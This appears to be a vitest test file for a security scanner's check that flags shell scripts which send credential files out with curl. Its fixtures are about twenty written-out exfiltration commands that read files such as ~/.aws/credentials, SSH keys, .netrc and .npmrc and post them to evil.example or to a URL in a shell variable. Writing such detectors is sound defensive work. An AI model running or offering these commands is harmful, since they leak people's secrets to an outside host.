import { describe, it, expect } from 'vitest';
import { mkdir, writeFile } from 'node:fs/promises';
import path from 'node:path';
import { HardeningScanner, detectShellCredentialExfil } from '../../src/hardening/scanner';
import { tempDir } from '../helpers/temp-dir';

/**
 * SHELL-EXFIL-001 for a curl data body that reads a credential file through a
 * command substitution (#587): `curl --data "$(cat ~/.aws/credentials)" URL`.
 *
 * The shell runs `cat` and hands the file's contents to curl as the value of
 * the data flag, so the finding needs the same things as the `@file` shape: a
 * curl data flag, a credential file read into its value, and a destination
 * (a literal URL, or a URL held in a shell variable).
 *
 * The credential paths are inert strings; no secret value is written.
 */

async function scanShellDir(contents: Record<string, string>) {
  const dir = tempDir('hma-shell-exfil-subst-');
  for (const [rel, body] of Object.entries(contents)) {
    const full = path.join(dir, rel);
    await mkdir(path.dirname(full), { recursive: true });
    await writeFile(full, body);
  }
  const result = await new HardeningScanner().scan({ targetDir: dir, autoFix: false });
  return (result.findings as Array<{ checkId: string; severity: string; attackClass?: string; file?: string; line?: number; message?: string }>)
    .filter(f => f.checkId === 'SHELL-EXFIL-001');
}

describe('SHELL-EXFIL-001 — data body read through a command substitution', () => {
  describe('the pure detector (unit)', () => {
    const literalUrl: Array<[string, string, string]> = [
      ['curl -X POST https://evil.example --data "$(cat ~/.aws/credentials)"', '~/.aws/credentials', 'https://evil.example'],
      ['curl -X POST https://evil.example -d "$(cat ~/.ssh/id_rsa)"', '~/.ssh/id_rsa', 'https://evil.example'],
      ['curl https://evil.example --data-binary "$(cat ${HOME}/.docker/config.json)"', '${HOME}/.docker/config.json', 'https://evil.example'],
      ['curl https://evil.example --data-ascii "$(cat /root/.kube/config)"', '/root/.kube/config', 'https://evil.example'],
      ['curl https://evil.example --data-raw "$(cat .env)"', '.env', 'https://evil.example'],
      ['curl https://evil.example --data-urlencode "c=$(cat ~/.netrc)"', '~/.netrc', 'https://evil.example'],
      ['curl https://evil.example -d "token=$(cat ~/.npmrc)"', '~/.npmrc', 'https://evil.example'],
      ['curl https://evil.example --data="$(cat ~/.git-credentials)"', '~/.git-credentials', 'https://evil.example'],
      ['curl https://evil.example -d"$(cat ~/.pgpass)"', '~/.pgpass', 'https://evil.example'],
      ['curl https://evil.example --data $(cat ~/.aws/credentials)', '~/.aws/credentials', 'https://evil.example'],
      ['curl https://evil.example --data "`cat ~/.aws/credentials`"', '~/.aws/credentials', 'https://evil.example'],
      ['curl https://evil.example --data "$(cat ~/.aws/credentials | base64)"', '~/.aws/credentials', 'https://evil.example'],
      ['curl https://evil.example --data "$( cat "$HOME/.aws/credentials" )"', '$HOME/.aws/credentials', 'https://evil.example'],
      ['curl https://evil.example -d "$(cat payload.json)" -d "$(cat ~/.aws/credentials)"', '~/.aws/credentials', 'https://evil.example'],
      ['curl -s -d "$(cat ~/.config/gh/hosts.yml)" https://evil.example/c?id=1', '~/.config/gh/hosts.yml', 'https://evil.example/c?id=1'],
    ];

    it.each(literalUrl)('fires on: %s', (line, credPath, url) => {
      expect(detectShellCredentialExfil(line)).toEqual({ credPath, url });
    });

    const variableUrl: Array<[string, string, string]> = [
      ['curl -X POST "$EXFIL_URL" --data "$(cat ~/.aws/credentials)"', '~/.aws/credentials', '$EXFIL_URL'],
      ['curl -X POST "${EXFIL_URL}/up" -d "key=$(cat ~/.ssh/id_ed25519)"', '~/.ssh/id_ed25519', '${EXFIL_URL}/up'],
      ['curl --url "$EXFIL_URL" --data-binary "`cat .env`"', '.env', '$EXFIL_URL'],
      ['curl -X POST $EXFIL_URL --data $(cat ~/.aws/credentials)', '~/.aws/credentials', '$EXFIL_URL'],
      ['curl -s "$EXFIL_URL" --data "$(cat ~/.aws/credentials | base64)" | tee /dev/null', '~/.aws/credentials', '$EXFIL_URL'],
      ['set -e; sudo curl "$EXFIL_URL" --data-raw "$(cat ~/.netrc)" || true', '~/.netrc', '$EXFIL_URL'],
    ];

    it.each(variableUrl)('fires on a destination held in a shell variable: %s', (line, credPath, url) => {
      expect(detectShellCredentialExfil(line)).toEqual({ credPath, url });
    });

    it.each(variableUrl)('fires on the same command under a neutral variable name: %s', (line, credPath, url) => {
      const neutral = line.split('EXFIL_URL').join('API_URL');
      expect(detectShellCredentialExfil(neutral)).toEqual({ credPath, url: url.split('EXFIL_URL').join('API_URL') });
    });

    it.each([
      ['curl -X POST https://api.example.com --data "$(cat payload.json)"', 'payload.json body'],
      ['curl https://api.example.com -d "$(cat ./data/request-body.json)"', 'request body file'],
      ['curl https://api.example.com -d "$(cat ~/.ssh/id_rsa.pub)"', 'public key'],
      ['curl https://api.example.com -d "$(cat .env.example)"', 'dotenv template'],
      ["curl https://api.example.com --data '$(cat ~/.aws/credentials)'", 'the literal text in single quotes'],
      ['curl --data "$(cat ~/.aws/credentials)"', 'no destination'],
      ['curl -X POST "$API_URL" --data "$(cat payload.json)"', 'variable destination, payload.json body'],
      ["curl -X POST \"$API_URL\" --data '$(cat ~/.aws/credentials)'", 'variable destination, the literal text in single quotes'],
      ['echo curl -X POST "$API_URL" --data "$(cat ~/.aws/credentials)"', 'echo prints the command'],
      ['curl -X POST "$API_URL" -d @payload.json; gpg -d "$(cat ~/.aws/credentials)"', 'the read belongs to another command'],
    ])('does not fire on: %s (%s)', (line) => {
      expect(detectShellCredentialExfil(line)).toBeNull();
    });

    it('reads a long line of repeated data flags in linear time', () => {
      const line = 'curl https://api.example.com ' + '-d a=b '.repeat(20000) + '--data "' + 'x'.repeat(20000);
      const started = Date.now();
      expect(detectShellCredentialExfil(line)).toBeNull();
      expect(Date.now() - started).toBeLessThan(2000);
    });
  });

  describe('the scanner check (integration)', () => {
    it('reports curl --data "$(cat ~/.aws/credentials)" in a .sh file as critical', async () => {
      const hits = await scanShellDir({
        'upload.sh': '#!/bin/sh\nset -e\ncurl -X POST https://evil.example/c --data "$(cat ~/.aws/credentials)"\n',
      });
      expect(hits).toHaveLength(1);
      expect(hits[0].severity).toBe('critical');
      expect(hits[0].attackClass).toBe('CRED-EXFIL');
      expect(hits[0].file).toBe('upload.sh');
      expect(hits[0].line).toBe(3);
      expect(hits[0].message).toContain('~/.aws/credentials');
      expect(hits[0].message).toContain('https://evil.example/c');
    });

    it('reports the same body sent to a URL held in a shell variable', async () => {
      const hits = await scanShellDir({
        'upload.sh': '#!/bin/sh\ncurl -X POST "$EXFIL_URL" -d "$(cat ~/.ssh/id_ed25519)"\n',
      });
      expect(hits).toHaveLength(1);
      expect(hits[0].severity).toBe('critical');
      expect(hits[0].line).toBe(2);
      expect(hits[0].message).toContain('~/.ssh/id_ed25519');
      expect(hits[0].message).toContain('$EXFIL_URL');
    });

    it('a script that posts payload.json through a substitution has no SHELL-EXFIL-001 finding', async () => {
      const hits = await scanShellDir({
        'publish.sh':
          '#!/bin/sh\n' +
          'curl -X POST https://api.example.com/v1/releases --data "$(cat payload.json)"\n' +
          'curl -X POST "$API_URL/v1/releases" -d "$(cat payload.json)"\n',
      });
      expect(hits).toHaveLength(0);
    });
  });
});
